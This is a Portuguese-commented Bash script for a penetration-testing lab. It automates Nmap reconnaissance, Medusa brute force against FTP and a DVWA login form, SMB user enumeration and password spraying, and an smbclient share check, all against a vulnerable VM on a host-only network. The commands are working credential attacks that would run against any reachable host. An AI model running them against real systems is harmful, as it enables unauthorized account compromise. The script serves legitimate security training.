#!/usr/bin/env bash
# ==============================================================================
# Projeto: Simulação de Força Bruta e Password Spraying com Medusa
# Autor: Erick Oliveira Ferrari (Zeta)
# Ambiente: Kali Linux -> VM alvo intencionalmente vulnerável (rede Host-Only)
# Uso: ./run_lab_medusa.sh <IP_ALVO> [PHPSESSID_DVWA]
# Exemplo: ./run_lab_medusa.sh <IP_ALVO>
#   -> se PHPSESSID não for informado, o script tenta capturá-lo automaticamente
#      via curl, fazendo login no DVWA (requer DVWA_USER/DVWA_PASS válidos).
#
# IMPORTANTE: não há IP padrão definido. Informe sempre o IP da SUA VM de
# laboratório como primeiro argumento. Substitua <IP_ALVO> pelo IP real
# atribuído à VM alvo na rede Host-Only (ex.: via `ip a` dentro da VM).
# ==============================================================================

set -uo pipefail
# Observação: não usamos 'set -e' global porque etapas do Medusa podem
# retornar código != 0 quando nenhuma credencial é encontrada, e isso
# não deve abortar o script inteiro.

if [[ -z "${1:-}" ]]; then
  echo "Uso: $0 <IP_ALVO> [PHPSESSID_DVWA]"
  echo "Informe o IP da sua VM de laboratório (não há valor padrão por segurança)."
  exit 1
fi

TARGET="$1"
PHPSESSID="${2:-}"
DVWA_USER="${DVWA_USER:-CHANGE_ME_USER}"
DVWA_PASS="${DVWA_PASS:-CHANGE_ME_PASS}"
BASE_DIR="$(pwd)"
WORDLIST_DIR="$BASE_DIR/wordlists"
EVIDENCE_DIR="$BASE_DIR/evidencias"
TIMESTAMP=$(date +"%Y%m%d_%H%M%S")

mkdir -p "$WORDLIST_DIR" "$EVIDENCE_DIR"

echo "[*] Iniciando automação de testes contra $TARGET ($TIMESTAMP)"
echo "[*] Logs serão salvos em: $EVIDENCE_DIR"

# 0. Checagem de conectividade com o alvo
echo "[*] Etapa 0a: Verificando se o alvo está ativo..."
if ! ping -c 1 -W 2 "$TARGET" > /dev/null 2>&1; then
  echo "[!] ERRO: Host $TARGET não respondeu ao ping. Verifique se a VM alvo está ligada"
  echo "    e se a rede Host-Only está configurada corretamente. Abortando."
  exit 1
fi
echo "[+] Host $TARGET está ativo."

# 1. Geração das wordlists controladas
# Observação: estes nomes de usuário/senha são exemplos genéricos de wordlists
# de laboratório (mesma lógica de listas públicas tipo SecLists) — ajuste
# conforme os usuários/senhas reais da sua VM de estudo.
cat << 'EOF' > "$WORDLIST_DIR/users.txt"
root
admin
testuser
service
dbuser
EOF

cat << 'EOF' > "$WORDLIST_DIR/passwords.txt"
123456
password
admin
changeme
root
toor
service
EOF

echo "[+] Wordlists geradas em $WORDLIST_DIR"

# 2. Reconhecimento inicial (Nmap sem DNS reverso para rede Host-Only)
echo "[*] Etapa 0b: Reconhecimento de serviços com Nmap..."
nmap -sV -n -p 21,80,139,445 "$TARGET" | tee "$EVIDENCE_DIR/00_nmap_recon_$TIMESTAMP.log"

# 3. Cenário 1: Força Bruta em FTP
echo "[*] Etapa 1: Executando força bruta no serviço FTP (porta 21)..."
medusa -h "$TARGET" \
  -U "$WORDLIST_DIR/users.txt" \
  -P "$WORDLIST_DIR/passwords.txt" \
  -M ftp -t 4 -f \
  | tee "$EVIDENCE_DIR/01_medusa_ftp_$TIMESTAMP.log" || echo "[!] Medusa (FTP) finalizou sem sucesso ou sem matches — continuando."

# 4. Cenário 2: Automação de Tentativas em Formulário Web (DVWA)
if [[ -z "$PHPSESSID" ]]; then
  echo "[*] PHPSESSID não informado — tentando capturar automaticamente via curl..."
  COOKIE_JAR="$BASE_DIR/.dvwa_cookies_$TIMESTAMP.txt"

  # Pega o PHPSESSID inicial e o token CSRF (user_token) da página de login
  LOGIN_PAGE=$(curl -s -c "$COOKIE_JAR" "http://$TARGET/dvwa/login.php")
  USER_TOKEN=$(echo "$LOGIN_PAGE" | grep -oP "user_token' value='\K[^']+" || true)

  if [[ -n "$USER_TOKEN" ]]; then
    curl -s -b "$COOKIE_JAR" -c "$COOKIE_JAR" \
      --data-urlencode "username=$DVWA_USER" \
      --data-urlencode "password=$DVWA_PASS" \
      --data-urlencode "user_token=$USER_TOKEN" \
      --data-urlencode "Login=Login" \
      "http://$TARGET/dvwa/login.php" > /dev/null

    PHPSESSID=$(grep -i PHPSESSID "$COOKIE_JAR" | awk '{print $7}' | tail -1)
  fi

  rm -f "$COOKIE_JAR"

  if [[ -n "$PHPSESSID" ]]; then
    echo "[+] PHPSESSID capturado automaticamente."
  else
    echo "[!] Não foi possível capturar o PHPSESSID automaticamente."
  fi
fi

if [[ -n "$PHPSESSID" ]]; then
  echo "[*] Etapa 2: Executando ataque no formulário web DVWA (nível Low)..."
  medusa -h "$TARGET" \
    -u "$DVWA_USER" \
    -P "$WORDLIST_DIR/passwords.txt" \
    -M web-form \
    -m FORM:"/dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" \
    -m FORM-DATA:"GET" \
    -m DENY-SIGNAL:"Username and/or password incorrect." \
    -m COOKIE:"security=low; PHPSESSID=$PHPSESSID" \
    -t 2 -f \
    | tee "$EVIDENCE_DIR/02_medusa_dvwa_$TIMESTAMP.log" || echo "[!] Medusa (DVWA) finalizou sem sucesso ou sem matches — continuando."
else
  echo "[!] Etapa 2 ignorada: PHPSESSID não informado e captura automática falhou."
fi

# 5. Cenário 3: Enumeração de Usuários e Password Spraying em SMB
echo "[*] Etapa 3a: Enumerando usuários válidos via SMB (Nmap NSE)..."
nmap -p 139,445 --script=smb-enum-users -n "$TARGET" \
  | tee "$EVIDENCE_DIR/03a_smb_enum_users_$TIMESTAMP.log" || echo "[!] Enumeração SMB falhou ou não retornou dados — continuando."

# Lista de usuários para o spraying — ajuste de acordo com os usuários
# identificados na etapa de enumeração acima.
cat << 'EOF' > "$WORDLIST_DIR/smb_users.txt"
testuser
service
sys
dbuser
EOF

echo "[*] Etapa 3b: Executando Password Spraying no SMB..."
# Sem '-f' aqui de propósito: em spraying, queremos mapear TODAS as contas
# vulneráveis à mesma senha, não parar no primeiro acerto.
# Substitua "CHANGE_ME_SPRAY_PASSWORD" pela senha a ser testada.
medusa -h "$TARGET" \
  -U "$WORDLIST_DIR/smb_users.txt" \
  -p "CHANGE_ME_SPRAY_PASSWORD" \
  -M smbnt -t 1 \
  | tee "$EVIDENCE_DIR/03b_medusa_smb_spray_$TIMESTAMP.log" || echo "[!] Medusa (SMB spray) finalizou sem sucesso ou sem matches — continuando."

# 6. Validação automatizada de acesso SMB (Listagem de shares)
echo "[*] Etapa 4: Validando acesso SMB com smbclient..."
# Substitua as credenciais abaixo pelas obtidas nas etapas anteriores.
smbclient -L "//$TARGET" -U "CHANGE_ME_USER%CHANGE_ME_PASS" \
  | tee "$EVIDENCE_DIR/04_validacao_smbclient_$TIMESTAMP.log" || echo "[!] smbclient falhou ou retornou erro — verifique credenciais/serviço."

echo "[+] Execução concluída! Verifique os arquivos gerados em $EVIDENCE_DIR"
